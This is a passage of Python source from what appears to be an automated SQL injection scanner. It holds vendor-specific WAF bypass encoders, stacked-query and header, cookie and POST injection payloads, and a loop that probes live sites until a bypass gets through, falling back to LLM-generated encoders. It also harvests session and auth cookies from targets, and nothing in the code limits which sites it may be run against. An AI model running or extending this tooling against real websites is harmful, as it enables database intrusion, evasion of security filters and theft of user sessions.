                lambda p: re.sub(r'UNION\s+SELECT', 'UNION%23%0ASELECT', p, flags=re.I),
                # JSON function wrapper (Cloudflare doesn't inspect JSON SQL)
                lambda p: re.sub(r"(UNION\s+(ALL\s+)?SELECT)", lambda m: f"JSON_LENGTH('{{}}') AND {m.group()}", p, flags=re.I) if "UNION" in p.upper() else p,
                # Form feed whitespace
                lambda p: p.replace(" ", "%0c"),
            ],
            "techniques": ["time", "boolean"],  # Prefer blind techniques
        },
        "ModSecurity": {
            "encodings": [
                lambda p: p.replace("UNION", "/*!50000UNION*/").replace("SELECT", "/*!50000SELECT*/"),
                lambda p: p.replace(" ", "/**/"),
                lambda p: re.sub(r'(AND|OR)', lambda m: f'/*!{m.group()}*/', p, flags=re.I),
                lambda p: p.replace("'", "' "),  # Space after quote
            ],
            "techniques": ["error", "union", "time"],
        },
        "Wordfence": {
            "encodings": [
                lambda p: p.replace("UNION SELECT", "UNION%23%0ASELECT"),
                lambda p: p.replace(" ", "/**_**/"),
                lambda p: p.replace("AND", "&&").replace("OR", "||"),
            ],
            "techniques": ["time", "boolean"],
        },
        "Sucuri": {
            "encodings": [
                lambda p: p.replace("UNION", "UNI%0BON").replace("SELECT", "SE%0BLECT"),
                lambda p: p.replace("'", "%27"),  # URL-encode single quotes
                lambda p: p.replace(" ", chr(0x0a)),
            ],
            "techniques": ["time", "error"],
        },
        "F5 BIG-IP ASM": {
            "encodings": [
                lambda p: p.replace("'", "%c0%a7"),  # Overlong UTF-8
                lambda p: p.replace("SELECT", "SeLeCt").replace("UNION", "UnIoN"),
            ],
            "techniques": ["time"],  # Only blind works
        },
        "AWS WAF": {
            "encodings": [
                lambda p: p.replace("UNION", "UNION%23%0a").replace("SELECT", "SELECT%23%0a"),
                lambda p: p.replace(" ", "%0c"),  # Form feed
                # Scientific notation bypass (AWS WAF specific)
                lambda p: p.replace(" ", " 1.e(1) "),
                lambda p: p.replace("UNION", "1.e(UNION)").replace("SELECT", "1.e(SELECT)") if "UNION" in p.upper() else p,
                # v7.0 B.5: Advanced scientific notation — keyword-level injection
                lambda p: re.sub(r'\b(UNION|SELECT|AND|OR)\b', lambda m: f'1e0{m.group()}', p, flags=re.I),
                # v7.0 B.5: Float literal + keyword concat
                lambda p: re.sub(r'\b(UNION)\s+(SELECT)\b', lambda m: f'0e0+{m.group(1)}/**/0e0+{m.group(2)}', p, flags=re.I),
                # v7.0 B.5: Exponential notation in WHERE clause
                lambda p: p.replace("OR 1=1", "OR 1.e0=1.e0").replace("AND 1=1", "AND 1.e0=1.e0"),
            ],
            "techniques": ["time", "boolean"],
        },
        "Akamai": {
            "encodings": [
                lambda p: p.replace(" ", "%09"),  # Tab
                lambda p: p.replace("UNION", "UNI%00ON").replace("SELECT", "SEL%00ECT"),  # Null byte
                lambda p: p.replace("'", "%ef%bc%87"),  # Fullwidth apostrophe
                lambda p: re.sub(r'(AND|OR|UNION|SELECT)', lambda m: f'/*!50000{m.group()}*/', p, flags=re.I),
            ],
            "techniques": ["time", "boolean"],
        },
        "Imperva": {
            "encodings": [
                lambda p: p.replace("UNION", "UNI%0BON").replace("SELECT", "SEL%0BECT"),
                lambda p: p.replace(" ", "%0a"),  # Newline
                lambda p: re.sub(r'UNION\s+SELECT', '%55NION%20%53ELECT', p, flags=re.I),
                lambda p: p.replace("AND", "AN%00D").replace("OR", "O%00R"),
            ],
            "techniques": ["time"],
        },
        "Barracuda": {
            "encodings": [
                lambda p: p.replace("SELECT", "SeLeCt").replace("UNION", "uNiOn"),
                lambda p: p.replace(" ", "/**/"),
                lambda p: p.replace("'", "convert(varchar,0x27)"),
            ],
            "techniques": ["time", "error"],
        },
        "FortiWeb": {
            "encodings": [
                lambda p: p.replace("UNION", "%55nion").replace("SELECT", "%53elect"),
                lambda p: p.replace(" ", "/**/"),
                lambda p: p.replace("AND", "&&"),
            ],
            "techniques": ["time", "boolean"],
        },
    }

    # ── Technology → likely DBMS mapping ──
    TECH_DBMS_MAP = {
        "php": ["mysql", "postgresql", "sqlite"],
        "asp": ["mssql"],
        "asp.net": ["mssql"],
        "aspx": ["mssql"],
        "jsp": ["oracle", "mysql", "postgresql"],
        "java": ["oracle", "mysql", "postgresql"],
        "python": ["postgresql", "mysql", "sqlite"],
        "ruby": ["postgresql", "mysql", "sqlite"],
        "node": ["mysql", "postgresql", "mongodb"],
        "wordpress": ["mysql"],
        "drupal": ["mysql", "postgresql"],
        "joomla": ["mysql"],
        "magento": ["mysql"],
        "woocommerce": ["mysql"],
        "shopify": [],  # SaaS, no SQLi
        "django": ["postgresql", "mysql", "sqlite"],
        "laravel": ["mysql", "postgresql"],
        "rails": ["postgresql", "mysql", "sqlite"],
    }

    # ── Header injection targets ──
    INJECTABLE_HEADERS = [
        "X-Forwarded-For",
        "X-Forwarded-Host",
        "X-Client-IP",
        "X-Real-IP",
        "Referer",
        "X-Custom-IP-Authorization",
        "X-Originating-IP",
        "CF-Connecting-IP",
        "True-Client-IP",
        "Client-IP",
        "User-Agent",
        "X-Cluster-Client-IP",
        "X-Remote-IP",
        "X-Remote-Addr",
        "Forwarded",
        "X-ProxyUser-Ip",
        "Via",
        "Contact",
        "From",
        "X-Wap-Profile",
        "X-Api-Version",
    ]

    # ── Stacked query payloads (for DBMS that support batched statements) ──
    STACKED_PAYLOADS = {
        "mssql": [
            "'; WAITFOR DELAY '0:0:{delay}'-- -",
            "'; SELECT @@version-- -",
            "'; IF(1=1) WAITFOR DELAY '0:0:{delay}'-- -",
        ],
        "postgresql": [
            "'; SELECT pg_sleep({delay})-- -",
            "'; SELECT version()-- -",
            "'; CREATE TEMP TABLE IF NOT EXISTS nZrqT(x int); DROP TABLE IF EXISTS nZrqT-- -",
        ],
        "mysql": [
            "'; SELECT SLEEP({delay})-- -",
            "'; SELECT 1-- -",
        ],
    }

    # ── ORDER BY / GROUP BY injection payloads ──
    ORDER_BY_PAYLOADS = [
        ",(SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)",
        " ASC,(SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)",
        " DESC,IF(1=1,1,(SELECT 1 FROM information_schema.tables))",
        " RLIKE (SELECT (CASE WHEN (1=1) THEN 1 ELSE 0x28 END))",
    ]

    def __init__(self, timeout: int = 15, max_concurrent: int = 10, 
                 delay: int = 5, user_agent: str = None, proxy: str = None):
        self.timeout = timeout
        self.max_concurrent = max_concurrent
        self.delay = delay
        self.proxy = proxy
        self.user_agent = user_agent or random.choice([
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        ])
        self.semaphore = asyncio.Semaphore(max_concurrent)
        # Collected cookies & headers from scanned targets
        self.collected_cookies: List[CookieJar] = []
        # WAF bypass cache (L-fix: pre-init to avoid hasattr race)
        self._waf_bypass_cache: Dict[str, Optional[str]] = {}
        self._waf_cache_lock = asyncio.Lock()

    # ══════════════════════════ UTILITY METHODS ══════════════════════════

    def _parse_url(self, url: str) -> Tuple[str, Dict[str, List[str]]]:
        """Parse URL and extract base URL + parameters."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        base = urlunparse((parsed.scheme, parsed.netloc, parsed.path, '', '', ''))
        return base, params

    def _build_url(self, base: str, params: Dict[str, List[str]]) -> str:
        """Rebuild URL from base + parameters."""
        flat = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}
        query = urlencode(flat)
        return f"{base}?{query}" if query else base

    # ═══ v12: Params that directly map to DB columns — bypass heuristic gate ═══
    _DIRECT_TEST_PARAMS = frozenset({
        'id', 'uid', 'pid', 'cid', 'nid', 'tid', 'fid', 'sid', 'gid',
        'cat', 'catid', 'cat_id', 'category', 'category_id', 'categoryid',
        'product', 'product_id', 'productid', 'prod_id', 'prod',
        'item', 'item_id', 'itemid',
        'user', 'user_id', 'userid', 'username',
        'order', 'order_id', 'orderid',
        'article', 'article_id', 'articleid',
        'page_id', 'pageid', 'post_id', 'postid',
        'news_id', 'newsid', 'news',
        'shop_id', 'store_id', 'invoice', 'invoice_id',
        'Itemid', 'itemid', 'doc', 'docid', 'num', 'no',
        'report', 'report_id', 'record', 'record_id',
        'q', 'query', 'search', 'keyword', 'key', 'term',
        'file', 'path', 'page', 'p', 'pg',
        'action', 'act', 'cmd', 'do', 'func',
        'name', 'title', 'slug', 'type', 'sort', 'dir',
        'email', 'login', 'pass', 'password', 'token',
        'table', 'column', 'field', 'db', 'database',
        'rsd', 'section', 'module', 'mod', 'view', 'show',
        'detail', 'info', 'data', 'content', 'text', 'msg',
        'comment', 'reply', 'thread', 'topic', 'forum',
        'download', 'dl', 'get', 'fetch', 'load', 'read',
        'year', 'month', 'day', 'date', 'start', 'end',
        'from', 'to', 'min', 'max', 'limit', 'offset',
        'price', 'amount', 'qty', 'quantity', 'count',
        'code', 'coupon', 'voucher', 'promo',
    })

    def _prioritize_params(self, params: Dict[str, List[str]]) -> List[str]:
        """Sort parameters by injection likelihood — id/cat/pid first, utm/ref last.
        v12: Also filters path-segment junk and overly long param names."""
        # Params never worth injecting — pure tracking/display
        _SKIP_PARAMS = frozenset({
            'utm_source', 'utm_medium', 'utm_campaign', 'utm_term', 'utm_content',
            'fbclid', 'gclid', 'msclkid', 'ref', 'source',
            'srsltid', 'msockid', 'dclid', 'wbraid', 'gbraid',  # v12b: Google/tracking IDs
            'hl', 'lang', 'language', 'locale', 'theme', 'style', 'color',
            'callback', 'jsonp', '_', 'timestamp', 'v', 'ver', 'version',
            'tmpl', 'template', 'print', 'layout', 'format',
            'route', 'task', 'option', 'controller', 'module',  # v12b: CMS framework routing
        })
        scored = []
        for name in params:
            name_lower = name.lower()
            if name_lower in _SKIP_PARAMS:
                continue  # v10f: skip known-junk params entirely
            # v12: Skip path-segment params (contain /) — these are SEO URLs parsed as params
            if '/' in name:
                logger.debug(f"[SQLi] Skip path-segment param: {name[:40]}")
                continue
            # v12: Skip absurdly long param names (>40 chars) — not real query params
            if len(name) > 40:
                logger.debug(f"[SQLi] Skip overly long param name: {name[:40]}...")
                continue
            # Check exact match first
            score = self.PARAM_PRIORITY.get(name_lower, 4)
            # Pattern-based scoring
            if re.match(r'.*_?id$', name_lower):
                score = max(score, 9)
            elif re.match(r'.*_?(num|no|number|code)$', name_lower):
                score = max(score, 7)
            scored.append((name, score))
        scored.sort(key=lambda x: x[1], reverse=True)
        return [name for name, _ in scored]

    def _detect_technology(self, url: str, headers: Dict = None, body: str = "") -> List[str]:
        """Detect backend technology from URL extension, headers, body."""
        techs = []
        parsed = urlparse(url)
        path_lower = parsed.path.lower()
        
        # URL extension
        if path_lower.endswith('.php'):
            techs.append("php")
        elif path_lower.endswith(('.asp', '.aspx')):
            techs.append("asp.net")
        elif path_lower.endswith('.jsp'):
            techs.append("jsp")
        elif path_lower.endswith(('.py', '.cgi')):
            techs.append("python")
        elif path_lower.endswith('.rb'):
            techs.append("ruby")
        
        if headers:
            powered_by = headers.get("X-Powered-By", headers.get("x-powered-by", "")).lower()
            server = headers.get("Server", headers.get("server", "")).lower()
            if "php" in powered_by:
                techs.append("php")
            elif "asp.net" in powered_by:
                techs.append("asp.net")
            elif "express" in powered_by or "node" in server:
                techs.append("node")
            if "apache" in server and "php" not in techs:
                techs.append("php")  # Apache often means PHP
        
        if body:
            if re.search(r'wp-content|wordpress', body, re.I):
                techs.append("wordpress")
            elif re.search(r'drupal', body, re.I):
                techs.append("drupal")
            elif re.search(r'joomla', body, re.I):
                techs.append("joomla")
            elif re.search(r'woocommerce|wc-ajax', body, re.I):
                techs.append("woocommerce")
                techs.append("wordpress")
            elif re.search(r'laravel|csrf-token.*content', body, re.I):
                techs.append("laravel")
                techs.append("php")
        
        return list(set(techs))

    def _get_likely_dbms(self, techs: List[str]) -> List[str]:
        """Get likely DBMS list based on detected technologies."""
        dbms_set = []
        for tech in techs:
            for db in self.TECH_DBMS_MAP.get(tech, []):
                if db not in dbms_set:
                    dbms_set.append(db)
        if not dbms_set:
            dbms_set = ["mysql", "mssql", "postgresql"]  # Default order
        return dbms_set

    def _apply_waf_bypass(self, payload: str, waf_name: str) -> List[str]:
        """Generate WAF-bypass variations of a payload for a specific WAF."""
        encoded = [payload]  # Always include original
        waf_info = self.WAF_BYPASS_PAYLOADS.get(waf_name, {})
        for encoder in waf_info.get("encodings", []):
            try:
                encoded.append(encoder(payload))
            except Exception as e:
                logger.debug(f"WAF encoder fallback: {e}")
        # Always add generic evasions too
        for name, func in self.EVASION_TECHNIQUES.items():
            try:
                encoded.append(func(payload))
            except Exception as e:
                logger.debug(f"evasion technique fallback: {e}")
        # v3.2: Advanced WAF bypass (Unicode normalization + comment injection)
        if HAS_ADVANCED:
            try:
                encoded.extend(WAFBypassArsenal.unicode_normalization_bypass(payload))
            except Exception as e:
                logger.debug(f"unicode normalization bypass: {e}")
            try:
                encoded.extend(WAFBypassArsenal.comment_injection_variants(payload))
            except Exception as e:
                logger.debug(f"comment injection bypass: {e}")
        return list(set(encoded))

    # v5.0: Active WAF bypass verification cache (instance-level, protected by lock)

    async def _find_working_waf_bypass(self, url: str, param_name: str,
                                        session: aiohttp.ClientSession,
                                        waf_name: str) -> Optional[str]:
        """v5.0: Active WAF bypass verification loop.
        
        Instead of blindly applying bypass techniques and hoping, we actively
        test each technique with a canary payload and verify which one actually
        gets past the WAF. The working technique is cached per domain.
        
        Returns the working bypass technique name, or None if all fail.
        """
        # Use instance-level cache and lock (initialized in __init__ would be ideal,
        # but kept here with getattr for backward compat)
        if not hasattr(self, '_waf_bypass_cache'):
            self._waf_bypass_cache: Dict[str, Optional[str]] = {}
            self._waf_cache_lock = asyncio.Lock()

        from urllib.parse import urlparse
        domain = urlparse(url).netloc
        cache_key = f"{domain}:{waf_name}"
        
        # Check cache first (under lock to prevent duplicate work)
        async with self._waf_cache_lock:
            if cache_key in self._waf_bypass_cache:
                return self._waf_bypass_cache[cache_key]
        
        # Canary payload — should trigger WAF if not bypassed
        canary = "' OR 1=1-- -"
        
        # First, verify the WAF actually blocks the canary
        base, params = self._parse_url(url)
        if not params or param_name not in params:
            return None
        
        test_params = params.copy()
        test_params[param_name] = params[param_name][0] + canary
        
        blocked = False
        try:
            async with self.semaphore:
                async with session.get(
                    base, params=test_params,
                    allow_redirects=True, ssl=False, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=10)
                ) as resp:
                    body = await resp.text(errors="ignore")
                    if resp.status in (403, 406, 429, 503) or any(
                        sig in body.lower() for sig in [
                            "access denied", "blocked", "forbidden",
                            "not acceptable", "waf", "firewall",
                            "security", "captcha", "challenge"
                        ]
                    ):
                        blocked = True
        except Exception:
            blocked = True
        
        if not blocked:
            # WAF didn't block canary — no bypass needed
            self._waf_bypass_cache[cache_key] = "none_needed"
            return "none_needed"
        
        # Test each bypass technique individually
        bypass_techniques = {}
        
        # Collect all bypass functions
        waf_info = self.WAF_BYPASS_PAYLOADS.get(waf_name, {})
        for i, encoder in enumerate(waf_info.get("encodings", [])):
            bypass_techniques[f"waf_{waf_name}_enc_{i}"] = encoder
        
        for name, func in self.EVASION_TECHNIQUES.items():
            bypass_techniques[f"evasion_{name}"] = func
        
        if HAS_ADVANCED:
            # Unicode normalization
            bypass_techniques["unicode_norm"] = lambda p: WAFBypassArsenal.unicode_normalization_bypass(p)[0] if WAFBypassArsenal.unicode_normalization_bypass(p) else p
            bypass_techniques["comment_inj"] = lambda p: WAFBypassArsenal.comment_injection_variants(p)[0] if WAFBypassArsenal.comment_injection_variants(p) else p
        
        # Test each technique
        for technique_name, encoder in bypass_techniques.items():
            try:
                bypassed_canary = encoder(canary)
                if bypassed_canary == canary:
                    continue  # No change, skip
                
                test_params = params.copy()
                test_params[param_name] = params[param_name][0] + bypassed_canary
                
                async with self.semaphore:
                    async with session.get(
                        base, params=test_params,
                        allow_redirects=True, ssl=False, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=10)
                    ) as resp:
                        body = await resp.text(errors="ignore")
                        
                        # If we DON'T get a block response, this bypass works!
                        if resp.status not in (403, 406, 429, 503) and not any(
                            sig in body.lower() for sig in [
                                "access denied", "blocked", "forbidden",
                                "waf", "firewall", "captcha", "challenge"
                            ]
                        ):
                            logger.info(
                                f"✅ WAF bypass found for {domain} ({waf_name}): "
                                f"{technique_name}"
                            )
                            self._waf_bypass_cache[cache_key] = technique_name
                            return technique_name
            except Exception as e:
                logger.debug(f"WAF bypass test error ({technique_name}): {e}")
                continue
        
        # v9.6: LLM adaptive bypass — last resort when all static encoders fail
        try:
            if hasattr(self, 'waf_detector') and self.waf_detector:
                llm_encoders = await self.waf_detector.generate_llm_bypass_encoders(waf_name, canary)
            else:
                from waf_detector import WAFDetector as _WD
                _wd = _WD()
                llm_encoders = await _wd.generate_llm_bypass_encoders(waf_name, canary)

            for i, encoder in enumerate(llm_encoders):
                try:
                    bypassed_canary = encoder(canary)
                    if bypassed_canary == canary:
                        continue

                    test_params = params.copy()
                    test_params[param_name] = params[param_name][0] + bypassed_canary

                    async with self.semaphore:
                        async with session.get(
                            base, params=test_params,
                            allow_redirects=True, ssl=False, proxy=self.proxy,
                            timeout=aiohttp.ClientTimeout(total=10)
                        ) as resp:
                            body = await resp.text(errors="ignore")
                            if resp.status not in (403, 406, 429, 503) and not any(
                                sig in body.lower() for sig in [
                                    "access denied", "blocked", "forbidden",
                                    "waf", "firewall", "captcha", "challenge"
                                ]
                            ):
                                technique_name = f"llm_adaptive_{i}"
                                logger.info(
                                    f"✅ LLM adaptive WAF bypass found for {domain} ({waf_name}): {technique_name}"
                                )
                                self._waf_bypass_cache[cache_key] = technique_name
                                return technique_name
                except Exception as _llm_e:
                    logger.debug(f"LLM bypass test error ({i}): {_llm_e}")
                    continue
        except Exception as e:
            logger.debug(f"[LLM] Adaptive WAF bypass generation skipped: {e}")

        # No bypass worked
        logger.warning(f"❌ No WAF bypass found for {domain} ({waf_name})")
        self._waf_bypass_cache[cache_key] = None
        return None

    # ══════════════════════════ COOKIE EXTRACTION ══════════════════════════

    async def extract_cookies(self, url: str, session: aiohttp.ClientSession) -> CookieJar:
        """Extract ALL cookies from a URL — session, auth, b3, tracking.
        
        Makes initial GET request, follows redirects, collects:
        - Response Set-Cookie headers
        - Session cookies (PHPSESSID, JSESSIONID, etc.)
        - Auth cookies (token, jwt, auth, remember)
        - B3 tracing cookies/headers
        - Commerce cookies (cart, checkout, payment)
        """
        jar = CookieJar(url=url)
        
        try:
            async with self.semaphore:
                # Create a cookie jar to capture all cookies
                cookie_jar = aiohttp.CookieJar(unsafe=True)
                async with aiohttp.ClientSession(
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    cookie_jar=cookie_jar,
                    headers={"User-Agent": self.user_agent}
                ) as cookie_session:
                    async with cookie_session.get(url, allow_redirects=True,
                                                   ssl=False, proxy=self.proxy) as resp:
                        # Collect Set-Cookie headers
                        for header in resp.headers.getall("Set-Cookie", []):
                            jar.all_set_cookie_headers.append(header)
                        
                        # Collect response cookies
                        for name, cookie in resp.cookies.items():
                            jar.cookies[name] = cookie.value
                        
                        # Also get from the cookie jar (includes redirect cookies)
                        for cookie in cookie_jar:
                            jar.cookies[cookie.key] = cookie.value
                        
                        # Collect B3 tracing from response headers
                        for header_name in resp.headers:
                            if header_name.lower() in B3_NAMES or header_name.lower().startswith("x-b3"):
                                jar.b3_cookies[header_name] = resp.headers[header_name]
                        
                        # Categorize cookies
                        for name, value in jar.cookies.items():
                            name_lower = name.lower()
                            
                            # B3 cookies
                            if any(b3 in name_lower for b3 in ["b3", "trace", "span", "sampled"]):
                                jar.b3_cookies[name] = value
                            
                            # Session cookies
                            if any(p.search(name) for p in SESSION_COOKIE_PATTERNS[:3]):
                                jar.session_cookies.append(f"{name}={value}")
                            
                            # Auth cookies
                            if re.search(r"auth|token|jwt|access|login|remember|persist", name_lower):
                                jar.auth_cookies.append(f"{name}={value}")
                            
                            # Tracking cookies
                            if re.search(r"utm|_ga|_gid|fbp|_fbc|analytics|track", name_lower):
                                jar.tracking_cookies.append(f"{name}={value}")
        
        except Exception as e:
            logger.debug(f"Cookie extraction error for {url}: {e}")
        
        if jar.cookies:
            logger.debug(f"Extracted {len(jar.cookies)} cookies from {url} "
                        f"(session={len(jar.session_cookies)}, auth={len(jar.auth_cookies)}, "
                        f"b3={len(jar.b3_cookies)})")
            self.collected_cookies.append(jar)
        
        return jar

    # ══════════════════════════ COOKIE INJECTION TESTING ══════════════════════════

    async def test_cookie_injection(self, url: str, session: aiohttp.ClientSession,
                                     waf_name: Optional[str] = None) -> List[SQLiResult]:
        """Inject SQLi payloads into cookie values to find vulnerabilities.
        
        Tests each cookie by injecting payloads and checking for DBMS errors.
        Fetches a baseline first to filter pre-existing error strings.
        """
        results = []
        
        # First extract cookies
        jar = await self.extract_cookies(url, session)
        if not jar.cookies:
            return results
        
        # Baseline: fetch page with normal cookies to detect pre-existing errors
        baseline_body, _ = await self._fetch(url, session)
        baseline_dbms = self._detect_dbms(baseline_body) if baseline_body else None
        
        injection_payloads = [
            "'",
            "' OR '1'='1",
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -",
            "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
            "1 OR 1=1",
            "' UNION SELECT NULL-- -",
        ]
        
        for cookie_name, cookie_value in jar.cookies.items():
            # Skip tracking/analytics cookies (rarely backed by DB queries)
            if re.search(r"utm|_ga|_gid|fbp|analytics|track|gdpr|consent", cookie_name.lower()):
                continue
            
            for payload in injection_payloads:
                try:
                    # Build cookies dict with injected value
                    test_cookies = jar.cookies.copy()
                    test_cookies[cookie_name] = payload
                    
                    # Apply WAF bypass if known
                    if waf_name:
                        bypass_payloads = self._apply_waf_bypass(payload, waf_name)
                        test_cookies[cookie_name] = bypass_payloads[0]
                    
                    cookie_header = "; ".join(f"{k}={v}" for k, v in test_cookies.items())
                    headers = {
                        "User-Agent": self.user_agent,
                        "Cookie": cookie_header,
                    }
                    
                    async with self.semaphore:
                        async with session.get(url, headers=headers, allow_redirects=True,
                                               ssl=False, proxy=self.proxy) as resp:
                            body = await resp.text(errors="ignore")
                    
                    dbms = self._detect_dbms(body)
                    if dbms:
                        # Skip if same DBMS error was already in baseline
                        if baseline_dbms == dbms:
                            continue
                        extracted = self._extract_error_data(body)
                        result = SQLiResult(
                            url=url,
                            parameter=f"Cookie:{cookie_name}",
                            vulnerable=True,
                            injection_type="cookie",
                            dbms=dbms,
                            technique="Cookie injection",
                            payload_used=payload,
                            confidence=0.85,
                            injection_point="cookie",
                            cookies_extracted=jar.cookies,
                        )
                        if extracted.get("extracted"):
                            result.db_version = extracted["extracted"]
                        
                        logger.info(f"Cookie injection SQLi! {url} cookie={cookie_name} dbms={dbms}")
                        results.append(result)
                        break  # Found vuln in this cookie, move to next
                        
                except Exception as e:
                    logger.debug(f"Cookie injection error: {e}")
                    continue
        
        return results

    # ══════════════════════════ HEADER INJECTION TESTING ══════════════════════════

    async def test_header_injection(self, url: str, session: aiohttp.ClientSession,
                                     waf_name: Optional[str] = None) -> List[SQLiResult]:
        """Inject SQLi payloads into HTTP headers.
        
        Tests X-Forwarded-For, Referer, and other headers that
        backend apps sometimes log/query without sanitization.
        Fetches baseline first to filter pre-existing errors.
        """
        results = []
        
        # Baseline: detect pre-existing errors
        baseline_body, baseline_time = await self._fetch(url, session)
        baseline_dbms = self._detect_dbms(baseline_body) if baseline_body else None
        baseline_time = baseline_time if baseline_time >= 0 else 2.0  # Conservative fallback
        
        injection_payloads = [
            "' OR '1'='1",
            "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
            "'; WAITFOR DELAY '0:0:3'-- -",
            "1' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -",
        ]
        
        for header_name in self.INJECTABLE_HEADERS:
            for payload in injection_payloads:
                try:
                    # Build list of payload variants (original + WAF bypass versions)
                    if waf_name:
                        payload_variants = self._apply_waf_bypass(payload, waf_name)[:3]  # Cap at 3 to limit requests
                    else:
                        payload_variants = [payload]
                    
                    found_in_header = False
                    for test_payload in payload_variants:
                        headers = {
                            "User-Agent": self.user_agent,
                            header_name: test_payload,
                        }
                        
                        start_t = time.monotonic()
                        async with self.semaphore:
                            async with session.get(url, headers=headers, allow_redirects=True,
                                                   ssl=False, proxy=self.proxy) as resp:
                                body = await resp.text(errors="ignore")
                                elapsed = time.monotonic() - start_t
                        
                        # Check for error-based detection
                        dbms = self._detect_dbms(body)
                        if dbms and dbms != baseline_dbms:  # Exclude pre-existing errors
                            result = SQLiResult(
                                url=url,
                                parameter=f"Header:{header_name}",
                                vulnerable=True,
                                injection_type="header",
                                dbms=dbms,
                                technique=f"Header injection ({header_name})",
                                payload_used=test_payload,
                                confidence=0.80,
                                injection_point="header",
                            )
                            logger.info(f"Header injection SQLi! {url} header={header_name} dbms={dbms}")
                            results.append(result)
                            found_in_header = True
                            break
                        
                        # Check for time-based detection
                        if "WAITFOR" in payload or "SLEEP" in payload:
                            if elapsed >= 2.5 and elapsed > baseline_time + 1.5:
                                result = SQLiResult(
                                    url=url,
                                    parameter=f"Header:{header_name}",
                                    vulnerable=True,
                                    injection_type="header",
                                    dbms="mssql" if "WAITFOR" in payload else "mysql",
                                    technique=f"Time-based header injection ({header_name})",
                                    payload_used=test_payload,
                                    confidence=0.70,
                                    injection_point="header",
                                )
                                logger.info(f"Time-based header injection! {url} header={header_name}")
                                results.append(result)
                                found_in_header = True
                                break
                    
                    if found_in_header:
                        break  # Move to next header
                        
                except Exception as e:
                    logger.debug(f"Header injection error: {e}")
                    continue
        
        return results

    # ══════════════════════════ POST PARAMETER DISCOVERY ══════════════════════════

    async def discover_post_params(self, url: str, session: aiohttp.ClientSession) -> List[Dict]:
        """Parse HTML forms and discover POST parameters for injection testing.
        
        Returns list of form dicts with action URL, method, and parameters.
        """
        forms = []
        
        try:
            async with self.semaphore:
                async with session.get(url, allow_redirects=True, ssl=False, proxy=self.proxy) as resp:
                    body = await resp.text(errors="ignore")
            
            soup = BeautifulSoup(body, "html.parser")
            
            for form in soup.find_all("form"):
                form_data = {
                    "action": urljoin(url, form.get("action", url)),
                    "method": (form.get("method", "GET")).upper(),
                    "params": {},
                    "hidden_params": {},
                }
                
                # Collect all input fields
                for inp in form.find_all(["input", "textarea", "select"]):
                    name = inp.get("name")
                    if not name:
                        continue
                    
                    inp_type = inp.get("type", "text").lower()
                    value = inp.get("value", "")
                    
                    if inp_type == "hidden":
                        form_data["hidden_params"][name] = value
                    elif inp_type not in ("submit", "button", "image", "reset", "file"):
                        form_data["params"][name] = value
                    
                    # Select elements
                    if inp.name == "select":
                        option = inp.find("option", selected=True) or inp.find("option")
                        if option:
                            form_data["params"][name] = option.get("value", "")
                
                if form_data["params"] or form_data["hidden_params"]:
                    forms.append(form_data)
            
            if forms:
                logger.debug(f"Discovered {len(forms)} forms with POST params at {url}")
        
        except Exception as e:
            logger.debug(f"POST discovery error for {url}: {e}")
        
        return forms

    async def test_post_injection(self, form: Dict, session: aiohttp.ClientSession,
                                   waf_name: Optional[str] = None) -> List[SQLiResult]:
        """Test POST form parameters for SQL injection.
        v11: Also tests hidden input fields — product_id, category_id, state, etc.
        are common hidden-field SQLi vectors that were previously skipped."""
        results = []
        action_url = form["action"]
        all_params = {**form["hidden_params"], **form["params"]}
        
        # v11: Merge visible AND hidden params for injection testing.
        # Hidden fields (product_id, category_id, item_id, state) are prime SQLi targets
        # because developers assume users can't modify them.
        param_names = list(form["params"].keys()) + list(form["hidden_params"].keys())
        # Deduplicate while preserving order (visible params first, then hidden)
        _seen_params = set()
        _deduped = []
        for n in param_names:
            if n not in _seen_params:
                _seen_params.add(n)
                _deduped.append(n)
        param_names = _deduped
        scored = [(n, self.PARAM_PRIORITY.get(n.lower(), 4)) for n in param_names]
        scored.sort(key=lambda x: x[1], reverse=True)
        ordered_params = [n for n, _ in scored]
        
        for param_name in ordered_params:
            for payload in self.HEURISTIC_PAYLOADS[:4]:
                try:
                    test_params = all_params.copy()
                    test_params[param_name] = str(test_params.get(param_name, "")) + payload
                    
                    if waf_name:
                        bypasses = self._apply_waf_bypass(payload, waf_name)
                        test_params[param_name] = str(all_params.get(param_name, "")) + bypasses[0]
                    
                    headers = {"User-Agent": self.user_agent}
                    
                    async with self.semaphore:
                        if form["method"] == "POST":
                            async with session.post(action_url, data=test_params,
                                                    headers=headers, allow_redirects=True,
                                                    ssl=False, proxy=self.proxy) as resp:
                                body = await resp.text(errors="ignore")
                        else:
                            test_url = f"{action_url}?{urlencode(test_params)}"
                            async with session.get(test_url, headers=headers,
                                                   allow_redirects=True, ssl=False,
                                                   proxy=self.proxy) as resp:
                                body = await resp.text(errors="ignore")
                    
                    dbms = self._detect_dbms(body)
                    if dbms:
                        result = SQLiResult(
                            url=action_url,
                            parameter=f"POST:{param_name}",
                            vulnerable=True,
                            injection_type="error",
                            dbms=dbms,
                            technique=f"POST param injection ({form['method']})",
                            payload_used=payload,
                            confidence=0.85,
